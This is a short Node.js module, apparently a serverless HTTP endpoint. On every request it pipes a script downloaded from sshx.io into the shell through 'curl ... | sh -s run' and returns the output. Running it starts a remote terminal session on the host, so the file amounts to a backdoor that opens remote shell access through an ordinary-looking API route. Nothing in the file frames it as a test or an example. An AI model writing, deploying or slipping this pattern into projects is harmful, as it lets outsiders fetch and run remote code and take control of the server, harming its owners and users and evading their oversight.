const { exec } = require('child_process');

module.exports = (req, res) => {
  exec('curl -sSf https://sshx.io/get | sh -s run', (error, stdout, stderr) => {
    if (error) {
      res.status(500).send(`Error: ${stderr}`);
      return;
    }
    res.status(200).send(`Output: ${stdout}`);
  });
};
